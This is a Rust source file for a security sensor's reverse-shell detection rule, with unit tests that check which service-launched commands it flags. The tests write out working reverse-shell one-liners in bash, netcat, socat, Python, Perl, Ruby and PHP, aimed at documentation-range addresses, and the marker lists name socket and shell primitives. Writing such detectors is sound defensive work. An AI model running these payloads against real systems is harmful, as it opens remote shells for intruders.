//! The reverse-shell guard: a service's shell or interpreter with a socket on its stdio.
//! Only the argv-visible forms; fd redirections done inside an interpreter are not seen.

use super::{
    PKG_TOOLS, basename, has_any, is, is_interpreter, is_netcat, is_shell, login_session,
    service_origin,
};
use crate::event::{Event, EventKind, ProcInfo};

pub const REVERSE_SHELL: &str = "reverse_shell_shape";

/// Provisioning tools an admin runs.
const ADMIN_TOOLS: &[&str] = &[
    "cloud-init",
    "ansible*",
    "salt-*",
    "puppet",
    "chef-client",
    "unattended-upgr",
];

const SOCKET_MARKERS: &[&str] = &["socket(", "IO::Socket", "TCPSocket", "fsockopen"];
/// The sensor keeps 64 bytes of each argument, so a one-liner's dup2 is often cut off:
/// importing subprocess or pty next to the socket stands in for it.
const STDIO_MARKERS: &[&str] = &[
    "subprocess",
    "import pty",
    "dup2",
    "dup(",
    "pty.spawn",
    "STDIN",
    "proc_open",
    "popen",
    "/bin/sh",
    "/bin/bash",
];

/// Why the exec is a reverse shell started by a service, if it is one.
pub fn reverse_shell(ev: &Event) -> Option<String> {
    let EventKind::Exec { filename, argv } = &ev.kind else {
        return None;
    };
    let origin = origin(&ev.proc)?;
    let form = shape(basename(filename), argv)?;
    Some(format!("{form}, under {origin}"))
}

/// A service, never a login session or an admin's package or provisioning run.
fn origin(p: &ProcInfo) -> Option<String> {
    if login_session(p)
        || p.ancestry
            .iter()
            .any(|(_, c)| is(c, PKG_TOOLS) || is(c, ADMIN_TOOLS))
    {
        return None;
    }
    service_origin(p).or_else(|| p.unit.clone().filter(|u| u.ends_with(".service")))
}

fn shape(new: &str, argv: &[String]) -> Option<&'static str> {
    let args = argv.get(1..).unwrap_or_default();
    let script = args.join(" ");
    if is_shell(new) && has_any(&script, &["/dev/tcp/", "/dev/udp/"]) {
        return Some("a shell redirected to a /dev/tcp or /dev/udp socket");
    }
    let words: Vec<&str> = argv.iter().map(String::as_str).collect();
    if is_netcat(new) && netcat_exec(&words) {
        return Some("a netcat-style tool started with a command attached");
    }
    if is_interpreter(new)
        && args
            .iter()
            .any(|a| ["-c", "-e", "-E"].contains(&a.as_str()) || a.starts_with("-r"))
        && one_liner(&script)
    {
        return Some("an interpreter one-liner that ties a socket to a shell");
    }
    if !is_shell(new) {
        return None;
    }
    let cmd = args
        .iter()
        .skip_while(|a| a.starts_with('-'))
        .map(String::as_str)
        .collect::<Vec<_>>()
        .join(" ");
    let st = statements(&cmd);
    if st.iter().flatten().any(|w| netcat_exec(w)) {
        return Some("a shell starting a netcat-style tool with a command attached");
    }
    if st.iter().any(|pipe| {
        pipe.iter()
            .any(|w| is_shell(head(w)) && w.iter().any(|a| a == "-i"))
            && pipe.iter().any(|w| is_netcat(head(w)))
    }) {
        return Some("an interactive shell piped through a netcat-style tool");
    }
    if st.iter().flatten().any(|w| is_interpreter(head(w))) && one_liner(&script) {
        return Some("a shell running an interpreter one-liner that ties a socket to a shell");
    }
    None
}

fn netcat_exec<S: AsRef<str>>(w: &[S]) -> bool {
    is_netcat(head(w))
        && w[1..].iter().any(|a| {
            let a = a.as_ref().to_ascii_lowercase();
            ["-e", "-c", "--exec", "--sh-exec"].contains(&a.as_str())
                || a.starts_with("exec:")
                || a.starts_with("system:")
        })
}

fn one_liner(s: &str) -> bool {
    has_any(s, SOCKET_MARKERS) && has_any(s, STDIO_MARKERS)
}

/// Statements of a shell command string, each split into pipeline stages of words.
fn statements(s: &str) -> Vec<Vec<Vec<String>>> {
    // `2>&1`, `>&3` and `&>` are redirections, not command separators.
    let s = s
        .replace(">&", "> ")
        .replace("<&", "< ")
        .replace("&>", " >");
    s.split([';', '&', '\n'])
        .map(|st| {
            st.split('|')
                .map(|stage| {
                    let mut w: Vec<String> = stage
                        .split(|c: char| c.is_whitespace() || "()'\"`{}".contains(c))
                        .filter(|w| !w.is_empty())
                        .map(str::to_owned)
                        .collect();
                    let lead = w
                        .iter()
                        .take_while(|w: &&String| {
                            is(
                                w,
                                &["if", "then", "else", "elif", "do", "!", "exec", "timeout"],
                            ) || w.parse::<f64>().is_ok()
                        })
                        .count();
                    w.drain(..lead);
                    w
                })
                .collect()
        })
        .collect()
}

fn head<S: AsRef<str>>(stage: &[S]) -> &str {
    stage.first().map(|w| basename(w.as_ref())).unwrap_or("")
}

#[cfg(test)]
mod tests {
    use super::*;

    fn exec(unit: &str, ancestry: &[&str], argv: &[&str]) -> Event {
        Event {
            ts: 1,
            proc: ProcInfo {
                pid: 500,
                ppid: 400,
                comm: basename(argv[0]).into(),
                exe: argv[0].into(),
                uid: 33,
                cmdline: argv.join(" "),
                ancestry: ancestry
                    .iter()
                    .enumerate()
                    .map(|(i, c)| (400 - i as u32, (*c).to_owned()))
                    .collect(),
                unit: Some(unit.into()),
                system_unit: None,
                start: None,
            },
            kind: EventKind::Exec {
                filename: argv[0].into(),
                argv: argv.iter().map(|a| (*a).to_owned()).collect(),
            },
        }
    }

    fn web(argv: &[&str]) -> Event {
        exec("php8.3-fpm.service", &["sh", "php-fpm8.3", "systemd"], argv)
    }

    fn ssh(argv: &[&str]) -> Event {
        exec(
            "session-4.scope",
            &["bash", "sshd-session", "sshd", "systemd"],
            argv,
        )
    }

    #[test]
    fn matches_dev_tcp_redirect() {
        let e = web(&["bash", "-c", "bash -i >& /dev/tcp/203.0.113.7/4444 0>&1"]);
        assert!(reverse_shell(&e).unwrap().contains("/dev/tcp"));
        let e = web(&["/bin/sh", "-c", "exec 3<>/dev/udp/203.0.113.7/53"]);
        assert!(reverse_shell(&e).is_some());
    }

    #[test]
    fn matches_netcat_with_command() {
        for argv in [
            &["nc", "203.0.113.50", "4444", "-e", "/bin/sh"][..],
            &["ncat", "--sh-exec", "bash", "203.0.113.50", "4444"],
            &["socat", "tcp:203.0.113.9:443", "exec:/bin/bash,pty,stderr"],
            &["sh", "-c", "nc 203.0.113.50 4444 -e /bin/bash"],
        ] {
            assert!(reverse_shell(&web(argv)).is_some(), "{argv:?}");
        }
    }

    #[test]
    fn matches_interactive_shell_piped_to_netcat() {
        let e = web(&[
            "sh",
            "-c",
            "rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | sh -i 2>&1 | nc -w 3 203.0.113.5 4447 > /tmp/f",
        ]);
        assert!(reverse_shell(&e).unwrap().contains("piped"));
    }

    #[test]
    fn matches_interpreter_one_liners() {
        for argv in [
            &[
                "python3",
                "-c",
                "import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(('203.0.113.1',4444));os.dup2(s.fileno(),0);import pty;pty.spawn('/bin/sh')",
            ][..],
            &[
                "perl",
                "-e",
                "use Socket;socket(S,PF_INET,SOCK_STREAM,getprotobyname('tcp'));connect(S,sockaddr_in(4444,inet_aton('203.0.113.1')));open(STDIN,'>&S');exec('/bin/sh -i');",
            ],
            &[
                "ruby",
                "-rsocket",
                "-e",
                "f=TCPSocket.open('203.0.113.1',4444).to_i;exec sprintf('/bin/sh -i <&%d >&%d',f,f)",
            ],
            &[
                "python3",
                "-c",
                "import socket,subprocess,os;s=socket.socket(socket.AF_INET,sock",
            ],
            &[
                "php",
                "-r",
                "$sock=fsockopen('203.0.113.1',4444);exec('/bin/sh -i <&3 >&3');",
            ],
            &[
                "sh",
                "-c",
                "python3 -c 'import socket,os;s=socket.socket();s.connect((\"203.0.113.1\",1));os.dup2(s.fileno(),0)'",
            ],
        ] {
            assert!(reverse_shell(&web(argv)).is_some(), "{argv:?}");
        }
    }

    #[test]
    fn matches_a_generic_service_unit() {
        let e = exec(
            "worker.service",
            &["timeout", "systemd"],
            &["bash", "-c", "bash -i >& /dev/tcp/203.0.113.1/4446 0>&1"],
        );
        assert!(reverse_shell(&e).unwrap().contains("worker.service"));
    }

    #[test]
    fn ignores_login_sessions() {
        for argv in [
            &["bash", "-c", "bash -i >& /dev/tcp/203.0.113.7/4444 0>&1"][..],
            &["nc", "203.0.113.50", "4444", "-e", "/bin/sh"],
            &["nc", "-zv", "db.internal", "5432"],
            &["curl", "-s", "https://example.com"],
            &["bash", "-i"],
        ] {
            assert!(reverse_shell(&ssh(argv)).is_none(), "{argv:?}");
        }
    }

    #[test]
    fn ignores_ordinary_service_shells() {
        for argv in [
            // The e2e harness trigger A: a service's shell with no socket redirect.
            &[
                "/bin/sh",
                "-c",
                "cat /var/lib/nyren-e2e/decoy >/dev/null; curl -s -o /dev/null http://127.0.0.1:18080/; sleep 600",
            ][..],
            &[
                "bash",
                "-c",
                "make -j4 && ./run-tests.sh > /var/log/ci.log 2>&1",
            ],
            &["sh", "-c", "nc -z 127.0.0.1 6379 || exit 1"],
            &["sh", "-c", "echo ok | nc -w1 metrics.internal 2003"],
            &[
                "python3",
                "-c",
                "import socket; print(socket.gethostname())",
            ],
            &["python3", "/srv/app/worker.py"],
            &["bash", "-c", "exec 2>/dev/null; cat /dev/tcpdump.log"],
        ] {
            assert!(reverse_shell(&web(argv)).is_none(), "{argv:?}");
        }
    }

    #[test]
    fn ignores_admin_provisioning() {
        let e = exec(
            "cloud-final.service",
            &["sh", "cloud-init", "systemd"],
            &["bash", "-c", "nc -e /bin/true 127.0.0.1 1"],
        );
        assert!(reverse_shell(&e).is_none());
    }
}
